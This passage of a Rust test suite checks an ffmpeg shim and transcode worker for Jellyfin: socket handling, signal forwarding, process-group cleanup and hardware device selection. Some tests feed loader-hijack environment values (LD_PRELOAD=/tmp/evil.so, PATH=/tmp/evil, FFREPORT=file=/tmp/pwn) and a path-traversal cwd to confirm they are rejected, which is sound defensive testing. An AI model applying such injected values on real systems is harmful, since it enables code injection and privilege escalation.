use af_hardware::RenderNode;
use af_transcode::argv::WORKER_LOCAL_PROTOCOL_WHITELIST;
use af_transcode::capabilities::{probe_capabilities, CapabilitiesConfig, TranscodeCapabilities};
use af_transcode::config::{
    DEFAULT_WORKER_MAX_JOBS, ENV_DISPATCHER_SOCKET, ENV_HANDSHAKE_TIMEOUT_MS, ENV_REAL_FFMPEG,
    ENV_SHIM_RECURSION_GUARD, ENV_WORKER_MAX_JOBS,
};
use af_transcode::protocol::{read_frame, write_frame, ErrorKind, Frame, StartRequest};
use af_transcode::worker::{bind_worker_socket, serve_worker_listener, WorkerConfig};
use nix::sys::signal::{kill, Signal};
use nix::unistd::Pid;
use std::fs;
use std::io::{BufRead, BufReader};
use std::os::unix::fs::{symlink, DirBuilderExt, PermissionsExt};
use std::os::unix::net::UnixListener as StdUnixListener;
use std::path::{Path, PathBuf};
use std::process::{Command as StdCommand, Stdio};
use std::sync::atomic::{AtomicU64, Ordering};
use std::time::{Duration, Instant};
use tokio::net::{UnixListener, UnixStream};
use tokio::sync::oneshot;

static FIXTURE_SEQ: AtomicU64 = AtomicU64::new(0);

struct TempDir {
    path: PathBuf,
}

impl TempDir {
    /// Creates a short, private `0700` fixture directory under `/tmp` so Unix socket paths
    /// stay well below Linux's 107-byte `sun_path` limit and pass worker parent-dir checks.
    fn new(tag: &str) -> Self {
        let seq = FIXTURE_SEQ.fetch_add(1, Ordering::Relaxed);
        let pid = std::process::id();
        let path = PathBuf::from(format!("/tmp/aft-{tag}-{pid}-{seq}"));
        let _ = fs::remove_dir_all(&path);
        fs::DirBuilder::new()
            .recursive(true)
            .mode(0o700)
            .create(&path)
            .expect("create private temp dir");
        Self { path }
    }

    fn path(&self) -> &Path {
        &self.path
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.path);
    }
}

fn write_executable_script(dir: &Path, name: &str, body: &str) -> PathBuf {
    let path = dir.join(name);
    fs::write(&path, body).expect("write script");
    fs::set_permissions(&path, fs::Permissions::from_mode(0o755)).expect("chmod +x");
    path
}

fn af_transcode_bin() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_af-transcode"))
}

fn symlink_ffmpeg_shim(dir: &Path) -> PathBuf {
    let shim_link = dir.join("ffmpeg");
    symlink(af_transcode_bin(), &shim_link).expect("symlink ffmpeg shim");
    shim_link
}

fn pid_is_alive(pid: i32) -> bool {
    match kill(Pid::from_raw(pid), None) {
        Ok(()) => true,
        Err(nix::errno::Errno::EPERM) => true,
        Err(_) => false,
    }
}

async fn start_fixture_worker(
    config: WorkerConfig,
) -> (oneshot::Sender<()>, tokio::task::JoinHandle<()>) {
    let validated_ffmpeg =
        af_transcode::validate_real_ffmpeg_path(&config.real_ffmpeg).expect("validate fake ffmpeg");
    let bound = bind_worker_socket(&config).expect("bind worker socket");
    let (tx, rx) = oneshot::channel();
    let handle = tokio::spawn(async move {
        let _ = serve_worker_listener(bound, config, validated_ffmpeg, async move {
            let _ = rx.await;
        })
        .await;
    });
    (tx, handle)
}

#[tokio::test]
async fn shim_falls_back_locally_on_missing_socket_and_run_local_and_filters_env() {
    let dir = TempDir::new("fallback");
    let shim = symlink_ffmpeg_shim(dir.path());
    let missing_sock = dir.path().join("missing.sock");

    let fake_ffmpeg = write_executable_script(
        dir.path(),
        "real-ffmpeg",
        "#!/bin/sh\nprintf 'LOCAL:%s\\n' \"$*\"\n",
    );

    // 1. Missing dispatcher socket -> definite pre-send failure -> local exec.
    let out = StdCommand::new(&shim)
        .args(["-i", "/srv/media/a.mkv", "-c:v", "h264_vaapi", "out.m3u8"])
        .env(ENV_REAL_FFMPEG, &fake_ffmpeg)
        .env(ENV_DISPATCHER_SOCKET, &missing_sock)
        .env_remove(ENV_SHIM_RECURSION_GUARD)
        .output()
        .expect("run shim with missing socket");
    assert!(out.status.success());
    assert_eq!(
        String::from_utf8_lossy(&out.stdout).trim(),
        "LOCAL:-i /srv/media/a.mkv -c:v h264_vaapi out.m3u8"
    );

    // 2. Dispatcher returns RunLocal -> local exec; also verify env_subset allowlist.
    let disp_sock = dir.path().join("disp.sock");
    let listener = UnixListener::bind(&disp_sock).expect("bind disp");
    let disp_task = tokio::spawn(async move {
        let (mut stream, _) = listener.accept().await.expect("accept");
        let frame = read_frame(&mut stream)
            .await
            .expect("read frame")
            .expect("start frame");
        let Frame::Start(req) = frame else {
            panic!("expected Start, got {frame:?}");
        };
        write_frame(&mut stream, &Frame::RunLocal)
            .await
            .expect("write RunLocal");
        req
    });

    let shim_clone = shim.clone();
    let fake_clone = fake_ffmpeg.clone();
    let disp_clone = disp_sock.clone();
    let tmp_val = dir.path().to_string_lossy().into_owned();
    let out = tokio::task::spawn_blocking(move || {
        StdCommand::new(&shim_clone)
            .args(["-i", "/srv/media/b.mkv", "-c:v", "libx264", "out.m3u8"])
            .env(ENV_REAL_FFMPEG, &fake_clone)
            .env(ENV_DISPATCHER_SOCKET, &disp_clone)
            .env("TMPDIR", &tmp_val)
            .env("TZ", "UTC")
            .env("LD_PRELOAD", "/tmp/evil.so")
            .env("LIBVA_DRIVERS_PATH", "/tmp/evil-va")
            .env("ARBITRARY_SECRET", "must-not-leak")
            .env_remove(ENV_SHIM_RECURSION_GUARD)
            .output()
            .expect("run shim RunLocal")
    })
    .await
    .expect("join shim");

    let start_req = disp_task.await.expect("dispatcher task");
    assert!(out.status.success());
    assert_eq!(
        String::from_utf8_lossy(&out.stdout).trim(),
        "LOCAL:-i /srv/media/b.mkv -c:v libx264 out.m3u8"
    );
    assert!(start_req
        .env_subset
        .iter()
        .any(|(k, v)| k == "TMPDIR" && v == &dir.path().to_string_lossy()));
    assert!(start_req
        .env_subset
        .iter()
        .any(|(k, v)| k == "TZ" && v == "UTC"));
    for forbidden in ["LD_PRELOAD", "LIBVA_DRIVERS_PATH", "ARBITRARY_SECRET"] {
        assert!(
            !start_req.env_subset.iter().any(|(k, _)| k == forbidden),
            "{forbidden} must never be included in Start.env_subset"
        );
    }
}

#[tokio::test]
async fn shim_refuses_duplicate_local_exec_after_ambiguous_start_or_dropped_stream() {
    let dir = TempDir::new("nodup");
    let shim = symlink_ffmpeg_shim(dir.path());
    let sentinel = dir.path().join("local_ran");
    let fake_ffmpeg = write_executable_script(
        dir.path(),
        "real-ffmpeg",
        &format!("#!/bin/sh\ntouch '{}'\nexit 0\n", sentinel.display()),
    );

    // Case A: Dispatcher reads full Start and stalls past shim's handshake timeout (ambiguous lost ack).
    let sock_timeout = dir.path().join("timeout.sock");
    let listener = UnixListener::bind(&sock_timeout).expect("bind timeout sock");
    let disp_eof = tokio::spawn(async move {
        let (mut stream, _) = listener.accept().await.expect("accept");
        let start = read_frame(&mut stream).await.expect("read").expect("start");
        assert!(matches!(start, Frame::Start(_)));
        // Wait for shim to time out and close its socket (signaling cleanup).
        let eof = tokio::time::timeout(Duration::from_secs(3), read_frame(&mut stream))
            .await
            .expect("shim must close socket on handshake timeout");
        matches!(eof, Ok(None))
    });

    let shim_a = shim.clone();
    let fake_a = fake_ffmpeg.clone();
    let sock_a = sock_timeout.clone();
    let out_a = tokio::task::spawn_blocking(move || {
        StdCommand::new(&shim_a)
            .args(["-i", "/srv/media/c.mkv", "-c:v", "h264_vaapi", "out.m3u8"])
            .env(ENV_REAL_FFMPEG, &fake_a)
            .env(ENV_DISPATCHER_SOCKET, &sock_a)
            .env(ENV_HANDSHAKE_TIMEOUT_MS, "200")
            .env_remove(ENV_SHIM_RECURSION_GUARD)
            .output()
            .expect("run shim timeout case")
    })
    .await
    .expect("join A");

    assert!(
        !out_a.status.success(),
        "ambiguous handshake timeout must fail non-zero"
    );
    assert!(
        !sentinel.exists(),
        "MUST NOT exec local ffmpeg after ambiguous full Start submission"
    );
    assert!(
        disp_eof.await.expect("disp task"),
        "shim must close socket on ambiguous timeout to trigger cleanup"
    );

    // Case B: Dispatcher closes socket immediately after reading full Start without replying.
    let sock_close = dir.path().join("close.sock");
    let listener = UnixListener::bind(&sock_close).expect("bind close sock");
    let disp_b = tokio::spawn(async move {
        let (mut stream, _) = listener.accept().await.expect("accept");
        let _ = read_frame(&mut stream).await;
        drop(stream);
    });

    let shim_b = shim.clone();
    let fake_b = fake_ffmpeg.clone();
    let sock_b = sock_close.clone();
    let out_b = tokio::task::spawn_blocking(move || {
        StdCommand::new(&shim_b)
            .args(["-i", "/srv/media/c.mkv", "-c:v", "h264_vaapi", "out.m3u8"])
            .env(ENV_REAL_FFMPEG, &fake_b)
            .env(ENV_DISPATCHER_SOCKET, &sock_b)
            .env_remove(ENV_SHIM_RECURSION_GUARD)
            .output()
            .expect("run shim close case")
    })
    .await
    .expect("join B");
    disp_b.await.unwrap();
    assert!(!out_b.status.success());
    assert!(
        !sentinel.exists(),
        "MUST NOT exec local ffmpeg after lost ack on closed socket"
    );

    // Case C: Dispatcher sends Started then drops stream mid-job.
    let sock_drop = dir.path().join("drop.sock");
    let listener = UnixListener::bind(&sock_drop).expect("bind drop sock");
    let disp_c = tokio::spawn(async move {
        let (mut stream, _) = listener.accept().await.expect("accept");
        let _ = read_frame(&mut stream).await;
        write_frame(&mut stream, &Frame::Started).await.unwrap();
        write_frame(&mut stream, &Frame::Stdout(b"partial".to_vec()))
            .await
            .unwrap();
        drop(stream);
    });

    let out_c = tokio::task::spawn_blocking(move || {
        StdCommand::new(&shim)
            .args(["-i", "/srv/media/c.mkv", "-c:v", "h264_vaapi", "out.m3u8"])
            .env(ENV_REAL_FFMPEG, &fake_ffmpeg)
            .env(ENV_DISPATCHER_SOCKET, &sock_drop)
            .env_remove(ENV_SHIM_RECURSION_GUARD)
            .output()
            .expect("run shim drop case")
    })
    .await
    .expect("join C");
    disp_c.await.unwrap();
    assert!(!out_c.status.success());
    assert!(
        !sentinel.exists(),
        "MUST NOT exec local ffmpeg when remote stream drops after Started"
    );
}

#[tokio::test]
async fn shim_and_worker_relay_stdout_stderr_stdin_eof_and_exit_code() {
    let dir = TempDir::new("io");
    let shim = symlink_ffmpeg_shim(dir.path());
    let worker_sock = dir.path().join("worker.sock");

    let fake_ffmpeg = write_executable_script(
        dir.path(),
        "real-ffmpeg",
        r#"#!/bin/sh
echo "OUT_ARGS:$*"
echo "OUT_TMPDIR:${TMPDIR:-unset}"
echo "OUT_LDPRELOAD:${LD_PRELOAD:-unset}"
echo "ERR_START" >&2
while IFS= read -r line; do
    echo "IN:$line"
done
echo "ERR_EOF" >&2
exit 42
"#,
    );

    let mut cfg = WorkerConfig::for_paths(worker_sock.clone(), fake_ffmpeg.clone());
    cfg.capabilities_override = Some(TranscodeCapabilities::default());
    let (shutdown_tx, worker_handle) = start_fixture_worker(cfg).await;

    let tmp_val = dir.path().to_string_lossy().into_owned();
    let cwd_dir = dir.path().to_path_buf();
    let shim_clone = shim.clone();
    let sock_clone = worker_sock.clone();
    let fake_clone = fake_ffmpeg.clone();
    let output = tokio::task::spawn_blocking(move || {
        let mut child = StdCommand::new(&shim_clone)
            .current_dir(&cwd_dir)
            .args([
                "-i",
                "/srv/media/in.mkv",
                "-c:v",
                "libx264",
                "/var/cache/jellyfin/transcodes/out.m3u8",
            ])
            .env(ENV_REAL_FFMPEG, &fake_clone)
            .env(ENV_DISPATCHER_SOCKET, &sock_clone)
            .env("TMPDIR", &tmp_val)
            .env("LD_PRELOAD", "/tmp/not-allowed.so")
            .env_remove(ENV_SHIM_RECURSION_GUARD)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .expect("spawn shim");

        {
            use std::io::Write;
            let mut stdin = child.stdin.take().expect("stdin");
            stdin.write_all(b"chunk-one\nq\n").expect("write stdin");
            // Dropping stdin sends EOF -> shim sends Frame::StdinEof -> worker closes child stdin.
        }
        child.wait_with_output().expect("wait shim")
    })
    .await
    .expect("join shim");

    let _ = shutdown_tx.send(());
    let _ = worker_handle.await;

    assert_eq!(output.status.code(), Some(42));
    let stdout = String::from_utf8_lossy(&output.stdout);
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stdout.contains(&format!(
        "OUT_ARGS:-protocol_whitelist {WORKER_LOCAL_PROTOCOL_WHITELIST} -i /srv/media/in.mkv -c:v libx264 /var/cache/jellyfin/transcodes/out.m3u8"
    )));
    assert!(stdout.contains(&format!("OUT_TMPDIR:{}", dir.path().display())));
    assert!(stdout.contains("OUT_LDPRELOAD:unset"));
    assert!(stdout.contains("IN:chunk-one\n"));
    assert!(stdout.contains("IN:q\n"));
    assert!(stderr.contains("ERR_START\n"));
    assert!(stderr.contains("ERR_EOF\n"));
}

#[tokio::test]
async fn shim_and_worker_forward_sigterm_and_sigint() {
    let dir = TempDir::new("signals");
    let shim = symlink_ffmpeg_shim(dir.path());
    let worker_sock = dir.path().join("worker.sock");

    let fake_ffmpeg = write_executable_script(
        dir.path(),
        "real-ffmpeg",
        r#"#!/bin/sh
trap 'echo CAUGHT_TERM; exit 77' TERM
trap 'echo CAUGHT_INT; exit 78' INT
echo READY
while :; do
    sleep 1 &
    wait $!
done
"#,
    );

    let mut cfg = WorkerConfig::for_paths(worker_sock.clone(), fake_ffmpeg.clone());
    cfg.capabilities_override = Some(TranscodeCapabilities::default());
    let (shutdown_tx, worker_handle) = start_fixture_worker(cfg).await;

    for (sig, expected_line, expected_code) in [
        (Signal::SIGTERM, "CAUGHT_TERM", 77),
        (Signal::SIGINT, "CAUGHT_INT", 78),
    ] {
        let shim_c = shim.clone();
        let fake_c = fake_ffmpeg.clone();
        let sock_c = worker_sock.clone();
        let cwd_dir = dir.path().to_path_buf();
        let tmp_val = dir.path().to_string_lossy().into_owned();
        let (code, output) = tokio::task::spawn_blocking(move || {
            let mut child = StdCommand::new(&shim_c)
                .current_dir(&cwd_dir)
                .args([
                    "-i",
                    "/srv/media/sig.mkv",
                    "-c:v",
                    "libx264",
                    "/var/cache/jellyfin/transcodes/out.m3u8",
                ])
                .env(ENV_REAL_FFMPEG, &fake_c)
                .env(ENV_DISPATCHER_SOCKET, &sock_c)
                .env("TMPDIR", &tmp_val)
                .env_remove(ENV_SHIM_RECURSION_GUARD)
                .stdin(Stdio::piped())
                .stdout(Stdio::piped())
                .stderr(Stdio::piped())
                .spawn()
                .expect("spawn shim");

            let _held_stdin = child.stdin.take();
            let mut reader = BufReader::new(child.stdout.take().expect("stdout"));
            let mut first_line = String::new();
            reader.read_line(&mut first_line).expect("read READY");
            assert_eq!(first_line.trim(), "READY");

            kill(Pid::from_raw(child.id() as i32), sig).expect("send signal to shim");

            let mut rest = String::new();
            use std::io::Read;
            reader.read_to_string(&mut rest).expect("read remaining");
            let status = child.wait().expect("wait shim");
            (status.code(), rest)
        })
        .await
        .expect("join signal test");

        assert_eq!(code, Some(expected_code), "signal {sig:?} exit code");
        assert!(
            output.contains(expected_line),
            "expected '{expected_line}' in stdout, got '{output}'"
        );
    }

    let _ = shutdown_tx.send(());
    let _ = worker_handle.await;
}

#[tokio::test]
async fn worker_kills_entire_process_group_when_socket_closes_without_exit() {
    let dir = TempDir::new("pgroup");
    let worker_sock = dir.path().join("worker.sock");
    let pid_file = dir.path().join("pids.txt");

    let fake_ffmpeg = write_executable_script(
        dir.path(),
        "real-ffmpeg",
        &format!(
            r#"#!/bin/sh
sleep 60 &
GRANDCHILD=$!
printf '%s %s\n' "$$" "$GRANDCHILD" > '{}'
echo SPAWNED
wait
"#,
            pid_file.display()
        ),
    );

    let mut cfg = WorkerConfig::for_paths(worker_sock.clone(), fake_ffmpeg);
    cfg.capabilities_override = Some(TranscodeCapabilities::default());
    let (shutdown_tx, worker_handle) = start_fixture_worker(cfg).await;

    let mut stream = UnixStream::connect(&worker_sock)
        .await
        .expect("connect worker");
    write_frame(
        &mut stream,
        &Frame::Start(StartRequest {
            args: vec![
                "-i".into(),
                "/srv/media/pg.mkv".into(),
                "/var/cache/jellyfin/transcodes/out.m3u8".into(),
            ],
            cwd: dir.path().to_string_lossy().into_owned(),
            env_subset: vec![],
        }),
    )
    .await
    .unwrap();

    assert_eq!(read_frame(&mut stream).await.unwrap(), Some(Frame::Started));
    let mut got_spawned = false;
    while let Some(frame) = read_frame(&mut stream).await.unwrap() {
        if let Frame::Stdout(bytes) = frame {
            if String::from_utf8_lossy(&bytes).contains("SPAWNED") {
                got_spawned = true;
                break;
            }
        }
    }
    assert!(got_spawned);

    let pid_text = fs::read_to_string(&pid_file).expect("read pid file");
    let pids: Vec<i32> = pid_text
        .split_whitespace()
        .map(|tok| tok.parse::<i32>().expect("pid"))
        .collect();
    assert_eq!(pids.len(), 2, "expected child and grandchild PIDs");
    assert!(pid_is_alive(pids[0]));
    assert!(pid_is_alive(pids[1]));

    // Abruptly close socket without sending Exit (simulates Jellyfin SIGKILL of shim).
    drop(stream);

    let deadline = Instant::now() + Duration::from_secs(3);
    while Instant::now() < deadline {
        if !pid_is_alive(pids[0]) && !pid_is_alive(pids[1]) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(30)).await;
    }

    assert!(!pid_is_alive(pids[0]), "fake ffmpeg child must be dead");
    assert!(
        !pid_is_alive(pids[1]),
        "grandchild process in ffmpeg process group must be dead"
    );

    let _ = shutdown_tx.send(());
    let _ = worker_handle.await;
}

#[tokio::test]
async fn worker_validates_start_env_cwd_concurrency_and_vendor_render_node_rewrite() {
    let dir = TempDir::new("validate");
    let worker_sock = dir.path().join("worker.sock");

    let fake_ffmpeg = write_executable_script(
        dir.path(),
        "real-ffmpeg",
        "#!/bin/sh\nprintf '%s\\n' \"$@\"\n",
    );

    let mut cfg = WorkerConfig::for_paths(worker_sock.clone(), fake_ffmpeg.clone());
    cfg.render_nodes_override = Some(vec![
        RenderNode {
            path: PathBuf::from("/dev/dri/renderD128"),
            vendor_id: Some("0x1002".to_string()), // AMD
        },
        RenderNode {
            path: PathBuf::from("/dev/dri/renderD129"),
            vendor_id: Some("0x8086".to_string()), // Intel
        },
    ]);
    let (shutdown_tx, worker_handle) = start_fixture_worker(cfg).await;

    // Verify socket permissions are restricted (0660, zero world bits).
    let sock_meta = fs::symlink_metadata(&worker_sock).expect("socket metadata");
    assert_eq!(sock_meta.permissions().mode() & 0o777, 0o660);

    // 1. Reject LD_PRELOAD / loader / arbitrary env vars.
    for bad_env in [
        ("LD_PRELOAD", "/tmp/evil.so"),
        ("LD_LIBRARY_PATH", "/tmp/evil"),
        ("PATH", "/tmp/evil"),
        ("LIBVA_DRIVERS_PATH", "/tmp/evil"),
        ("FFREPORT", "file=/tmp/pwn"),
    ] {
        let mut s = UnixStream::connect(&worker_sock).await.unwrap();
        write_frame(
            &mut s,
            &Frame::Start(StartRequest {
                args: vec!["-i".into(), "/srv/media/x.mkv".into(), "out.m3u8".into()],
                cwd: dir.path().to_string_lossy().into_owned(),
                env_subset: vec![(bad_env.0.into(), bad_env.1.into())],
            }),
        )
        .await
        .unwrap();
        let reply = read_frame(&mut s).await.unwrap().expect("error reply");
        assert!(
            matches!(
                reply,
                Frame::Error {
                    kind: ErrorKind::InvalidRequest,
                    ..
                }
            ),
            "expected InvalidRequest for env {}, got {:?}",
            bad_env.0,
            reply
        );
    }

    // 2. Reject invalid cwd syntax (empty / relative / traversal) and empty args / NUL args.
    for (args, cwd) in [
        (vec![], dir.path().to_string_lossy().into_owned()),
        (
            vec!["-i".into(), "a\0b".into()],
            dir.path().to_string_lossy().into_owned(),
        ),
        (vec!["-i".into(), "a.mkv".into()], "".into()),
        (vec!["-i".into(), "a.mkv".into()], "relative/dir".into()),
        (vec!["-i".into(), "a.mkv".into()], "/tmp/../etc".into()),
    ] {
        let mut s = UnixStream::connect(&worker_sock).await.unwrap();
        write_frame(
            &mut s,
            &Frame::Start(StartRequest {
                args,
                cwd,
                env_subset: vec![],
            }),
        )
        .await
        .unwrap();
        let reply = read_frame(&mut s).await.unwrap().expect("error reply");
        assert!(
            matches!(
                reply,
                Frame::Error {
                    kind: ErrorKind::InvalidRequest,
                    ..
                }
            ),
            "expected InvalidRequest, got {reply:?}"
        );
    }

    // 3. Reject wrong first frame with ProtocolViolation.
    {
        let mut s = UnixStream::connect(&worker_sock).await.unwrap();
        write_frame(&mut s, &Frame::Stdin(b"hi".to_vec()))
            .await
            .unwrap();
        let reply = read_frame(&mut s).await.unwrap().expect("error reply");
        assert!(matches!(
            reply,
            Frame::Error {
                kind: ErrorKind::ProtocolViolation,
                ..
            }
        ));
    }

    // 4. QSV job selects Intel renderD129 (skipping AMD renderD128) and rewrites ONLY device slots.
    {
        let mut s = UnixStream::connect(&worker_sock).await.unwrap();
        write_frame(
            &mut s,
            &Frame::Start(StartRequest {
                args: vec![
                    "-init_hw_device".into(),
                    "vaapi=va:/dev/dri/renderD128,driver=iHD".into(),
                    "-init_hw_device".into(),
                    "qsv=qs@va".into(),
                    "-hwaccel".into(),
                    "qsv".into(),
                    "-i".into(),
                    "/srv/media/dev/dri/renderD128/clip.mkv".into(),
                    "-c:v".into(),
                    "hevc_qsv".into(),
                    "/var/cache/jellyfin/transcodes/out.m3u8".into(),
                ],
                cwd: dir.path().to_string_lossy().into_owned(),
                env_subset: vec![],
            }),
        )
        .await
        .unwrap();
        assert_eq!(read_frame(&mut s).await.unwrap(), Some(Frame::Started));
        let mut out = Vec::new();
        while let Some(frame) = read_frame(&mut s).await.unwrap() {
            match frame {
                Frame::Stdout(b) => out.extend_from_slice(&b),
                Frame::Exit(code) => {
                    assert_eq!(code, 0);
                    break;
                }
                other => panic!("unexpected frame: {other:?}"),
            }
        }
        let lines: Vec<String> = String::from_utf8_lossy(&out)
            .lines()
            .map(ToString::to_string)
            .collect();
        assert_eq!(lines[1], "vaapi=va:/dev/dri/renderD129,driver=iHD");
        assert_eq!(lines[6], "-protocol_whitelist");
        assert_eq!(lines[7], WORKER_LOCAL_PROTOCOL_WHITELIST);
        assert_eq!(lines[8], "-i");
        assert_eq!(lines[9], "/srv/media/dev/dri/renderD128/clip.mkv");
    }

    let _ = shutdown_tx.send(());
    let _ = worker_handle.await;

    // 5. DeviceUnavailable when QSV requested on AMD-only worker + Busy concurrency cap.
    let slow_ffmpeg = write_executable_script(dir.path(), "slow-ffmpeg", "#!/bin/sh\nsleep 2\n");
    let worker_sock2 = dir.path().join("worker2.sock");
    let mut cfg2 = WorkerConfig::for_paths(worker_sock2.clone(), slow_ffmpeg);
    cfg2.max_concurrent_jobs = 1;
    cfg2.render_nodes_override = Some(vec![RenderNode {
        path: PathBuf::from("/dev/dri/renderD128"),
        vendor_id: Some("0x1002".to_string()), // AMD only
    }]);
    cfg2.capabilities_override = Some(TranscodeCapabilities::default());
    let (shutdown_tx2, worker_handle2) = start_fixture_worker(cfg2).await;

    // QSV fails with DeviceUnavailable on AMD-only worker.
    {
        let mut s = UnixStream::connect(&worker_sock2).await.unwrap();
        write_frame(
            &mut s,
            &Frame::Start(StartRequest {
                args: vec![
                    "-qsv_device".into(),
                    "/dev/dri/renderD128".into(),
                    "-i".into(),
                    "/srv/media/x.mkv".into(),
                    "-c:v".into(),
                    "hevc_qsv".into(),
                    "/var/cache/jellyfin/transcodes/out.m3u8".into(),
                ],
                cwd: dir.path().to_string_lossy().into_owned(),
                env_subset: vec![],
            }),
        )
        .await
        .unwrap();
        let reply = read_frame(&mut s).await.unwrap().expect("error reply");
        assert!(matches!(
            reply,
            Frame::Error {
                kind: ErrorKind::DeviceUnavailable,
                ..
            }
        ));
    }

    // Hold the 1 concurrency slot with job 1 -> job 2 must receive ErrorKind::Busy.
    let mut s1 = UnixStream::connect(&worker_sock2).await.unwrap();
    write_frame(
        &mut s1,
        &Frame::Start(StartRequest {
            args: vec![
                "-i".into(),
                "/srv/media/1.mkv".into(),
                "/var/cache/jellyfin/transcodes/out.m3u8".into(),
            ],
            cwd: dir.path().to_string_lossy().into_owned(),
            env_subset: vec![],
        }),
    )
    .await
    .unwrap();
    assert_eq!(read_frame(&mut s1).await.unwrap(), Some(Frame::Started));

    let mut s2 = UnixStream::connect(&worker_sock2).await.unwrap();
    write_frame(
        &mut s2,
        &Frame::Start(StartRequest {
            args: vec![
                "-i".into(),
                "/srv/media/2.mkv".into(),
                "/var/cache/jellyfin/transcodes/out.m3u8".into(),
            ],
            cwd: dir.path().to_string_lossy().into_owned(),
            env_subset: vec![],
        }),
    )
    .await
    .unwrap();
    let busy_reply = read_frame(&mut s2).await.unwrap().expect("busy reply");
    assert!(matches!(
        busy_reply,
        Frame::Error {
            kind: ErrorKind::Busy,
            ..
        }
    ));

    drop(s1);
    let _ = shutdown_tx2.send(());
    let _ = worker_handle2.await;
}

#[tokio::test]
async fn worker_socket_binding_enforces_ownership_permissions_and_stale_safety() {
    let dir = TempDir::new("socksec");
    let fake_ffmpeg = write_executable_script(dir.path(), "real-ffmpeg", "#!/bin/sh\nexit 0\n");

    // 1. Refuse world-writable parent directory
    let ww_dir = dir.path().join("ww");
    fs::create_dir(&ww_dir).unwrap();
    fs::set_permissions(&ww_dir, fs::Permissions::from_mode(0o777)).unwrap();
    let ww_cfg = WorkerConfig::for_paths(ww_dir.join("w.sock"), fake_ffmpeg.clone());
    assert!(bind_worker_socket(&ww_cfg).is_err());

    // 2. Refuse symlinked parent directory
    let real_parent = dir.path().join("real");
    fs::DirBuilder::new()
        .mode(0o700)
        .create(&real_parent)
        .unwrap();
    let sym_parent = dir.path().join("sym");
    symlink(&real_parent, &sym_parent).unwrap();
    let sym_cfg = WorkerConfig::for_paths(sym_parent.join("w.sock"), fake_ffmpeg.clone());
    assert!(bind_worker_socket(&sym_cfg).is_err());

    // 3. Refuse to overwrite a regular file at socket_path
    let regular_file = real_parent.join("not-a-sock");
    fs::write(&regular_file, b"keep-me").unwrap();
    let reg_cfg = WorkerConfig::for_paths(regular_file.clone(), fake_ffmpeg.clone());
    assert!(bind_worker_socket(&reg_cfg).is_err());
    assert_eq!(fs::read(&regular_file).unwrap(), b"keep-me");

    // 4. Safely replace a confirmed stale socket, but refuse to hijack a live listening socket
    let sock_path = real_parent.join("worker.sock");
    {
        let stale_listener = StdUnixListener::bind(&sock_path).unwrap();
        drop(stale_listener); // Leaves stale socket file on disk
    }
    assert!(sock_path.exists());

    let mut cfg = WorkerConfig::for_paths(sock_path.clone(), fake_ffmpeg.clone());
    cfg.socket_mode = 0o600;
    let bound = bind_worker_socket(&cfg).expect("must recover stale socket");
    let mode = fs::symlink_metadata(&sock_path)
        .unwrap()
        .permissions()
        .mode()
        & 0o777;
    assert_eq!(mode, 0o600);

    // Live listener is active -> second bind MUST fail and NOT remove the live socket!
    assert!(bind_worker_socket(&cfg).is_err());
    assert!(sock_path.exists());

    // Dropping BoundWorkerSocket cleans up our socket cleanly.
    drop(bound);
    assert!(!sock_path.exists());
}

#[tokio::test]
async fn capabilities_probe_and_cli_use_af_hardware_and_disposable_fixtures() {
    let dir = TempDir::new("caps");
    let fake_ffmpeg = write_executable_script(
        dir.path(),
        "real-ffmpeg",
        r#"#!/bin/sh
if [ "$1" = "-version" ]; then
    echo "ffmpeg version 8.1.3-Jellyfin Copyright (c) 2000-2026 the FFmpeg developers"
    exit 0
fi
if [ "$1" = "-hide_banner" ] && [ "$2" = "-encoders" ]; then
    cat <<'EOF'
Encoders:
 V..... = Video
 ------
 V....D h264_vaapi           H.264/AVC (VAAPI)
 V..... hevc_qsv             HEVC (Intel Quick Sync)
 V....D libx264              libx264 H.264
 A....D aac                  AAC
EOF
    exit 0
fi
exit 1
"#,
    );
    let fake_dpkg = write_executable_script(
        dir.path(),
        "dpkg-query",
        "#!/bin/sh\nprintf 'unknown ok not-installed\\tjellyfin-ffmpeg\\t\\ninstall ok installed\\tjellyfin-ffmpeg8\\t8.1.3-1-trixie\\n'\n",
    );

    let cfg = CapabilitiesConfig {
        real_ffmpeg: fake_ffmpeg.clone(),
        dpkg_query_path: Some(fake_dpkg),
        vainfo_path: None,
        render_nodes_override: Some(vec![RenderNode {
            path: PathBuf::from("/dev/dri/renderD128"),
            vendor_id: Some("0x8086".to_string()),
        }]),
        probe_timeout: Duration::from_secs(5),
        vulkan_compute_override: None,
        vulkan_video_override: None,
    };

    let report = probe_capabilities(&cfg).await.expect("probe capabilities");
    assert_eq!(report.ffmpeg_version.as_deref(), Some("8.1.3-Jellyfin"));
    assert_eq!(report.package_name.as_deref(), Some("jellyfin-ffmpeg8"));
    assert_eq!(report.package_version.as_deref(), Some("8.1.3-1-trixie"));
    assert_eq!(report.encoders, vec!["h264_vaapi", "hevc_qsv", "libx264"]);
    assert_eq!(report.render_nodes.len(), 1);
    assert_eq!(report.render_nodes[0].path, "/dev/dri/renderD128");
    assert_eq!(report.render_nodes[0].vendor_id.as_deref(), Some("0x8086"));
    assert_eq!(report.render_nodes[0].vendor.as_deref(), Some("intel"));
    assert_eq!(
        report.primary_render_node.as_deref(),
        Some("/dev/dri/renderD128")
    );

    // Exercise `af-transcode capabilities` CLI end-to-end (invokes real `af_hardware::detect_render_nodes()`).
    let out = StdCommand::new(af_transcode_bin())
        .arg("capabilities")
        .env(ENV_REAL_FFMPEG, &fake_ffmpeg)
        .output()
        .expect("run af-transcode capabilities");
    assert!(out.status.success(), "capabilities CLI failed");
    let parsed: TranscodeCapabilities =
        serde_json::from_slice(&out.stdout).expect("valid capabilities JSON");
    assert_eq!(parsed.ffmpeg_version.as_deref(), Some("8.1.3-Jellyfin"));
    assert_eq!(parsed.encoders, vec!["h264_vaapi", "hevc_qsv", "libx264"]);
    assert_eq!(parsed.worker_max_jobs, Some(DEFAULT_WORKER_MAX_JOBS));

    // Verify `AF_TRANSCODE_WORKER_MAX_JOBS` is advertised in `worker_max_jobs`.
    let out_custom = StdCommand::new(af_transcode_bin())
        .arg("capabilities")
        .env(ENV_REAL_FFMPEG, &fake_ffmpeg)
        .env(ENV_WORKER_MAX_JOBS, "12")
        .output()
